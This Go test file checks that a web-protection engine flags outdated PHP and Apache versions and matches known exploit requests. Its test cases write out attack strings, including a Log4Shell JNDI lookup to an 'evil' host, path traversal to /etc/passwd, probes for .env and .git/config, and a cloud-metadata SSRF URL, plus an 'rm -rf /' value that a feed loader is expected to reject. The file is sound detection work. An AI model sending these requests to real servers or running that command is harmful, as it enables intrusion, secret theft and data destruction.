package advisory

import (
	"testing"

	"github.com/snowsoft/trustwall/internal/inventory"
)

func TestEoLDetectionAndModernExploitSignatures(t *testing.T) {
	inv := []inventory.Component{
		{Name: "php", Version: inventory.ParseSemver("7.4.33"), Binary: "/usr/local/php74/bin/php"},
		{Name: "php", Version: inventory.ParseSemver("8.3.14"), Binary: "/usr/bin/php8.3"},
		{Name: "apache", Version: inventory.ParseSemver("2.4.49"), Binary: "httpd"},
	}

	eng := NewEngine()
	findings := eng.EvaluateInventory(inv)
	if len(findings) < 2 {
		t.Fatalf("expected EoL/CVE findings for PHP 7.4 and Apache 2.4.49, got %+v", findings)
	}
	if eng.RecommendedMultiplier("php", findings) <= 1.0 {
		t.Fatalf("expected tightened virtual-patch multiplier (>1.0) for host with EoL PHP")
	}

	// Modern 2024-2026 exploit attempts must match accurately.
	malicious := []struct {
		line string
		want string
	}{
		{"GET /index.php?%ad-d+allow_url_include=1 HTTP/1.1", "CVE-2024-4577"},
		{"GET /cgi-bin/.%2e/.%2e/etc/passwd HTTP/1.1", "CVE-2021-41773"},
		{"GET /.env HTTP/1.1", "SECRET-PROBE"},
		{"GET /.git/config HTTP/1.1", "SECRET-PROBE"},
		{"GET /vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php HTTP/1.1", "PHPUNIT-RCE"},
		{"GET /proxy?url=http://169.254.169.254/latest/meta-data/ HTTP/1.1", "CLOUD-SSRF"},
		{"POST /xmlrpc.php HTTP/1.1", "WP-XMLRPC"},
		{"GET / HTTP/1.1 User-Agent: ${jndi:ldap://evil/a}", "LOG4SHELL"},
	}
	for _, tc := range malicious {
		hit, ok := eng.MatchLine(tc.line)
		if !ok || hit.ID != tc.want {
			t.Fatalf("expected %q on %q, got (%+v, %v)", tc.want, tc.line, hit, ok)
		}
	}

	// Benign requests MUST NOT match!
	for _, benign := range []string{
		"GET /about HTTP/1.1 200",
		"GET /index.php?page=2 HTTP/1.1 200",
		"GET /products/env-friendly-bag HTTP/1.1 200",
	} {
		if hit, ok := eng.MatchLine(benign); ok {
			t.Fatalf("benign line %q falsely matched %+v", benign, hit)
		}
	}
}

func TestLoadAdvisoryFeedRejectsUnknownFieldsAndBadRegex(t *testing.T) {
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"exec":"rm -rf /"}`)); err == nil {
		t.Fatalf("expected unknown exec field rejected")
	}
	if _, err := LoadAdvisoryFeedJSON([]byte(`{"schema":"trustwall.advisory.v1","version":1,"signatures":[{"id":"bad","pattern":"[unclosed","severity":30}]}`)); err == nil {
		t.Fatalf("expected invalid RE2 regex rejected")
	}
	okJSON := []byte(`{"schema":"trustwall.advisory.v1","version":2,"signatures":[{"id":"custom-cve","pattern":"exploit_xyz","severity":40}]}`)
	feed, err := LoadAdvisoryFeedJSON(okJSON)
	if err != nil || len(feed.Compiled) != 1 {
		t.Fatalf("expected valid advisory feed, got (%+v, %v)", feed, err)
	}
}
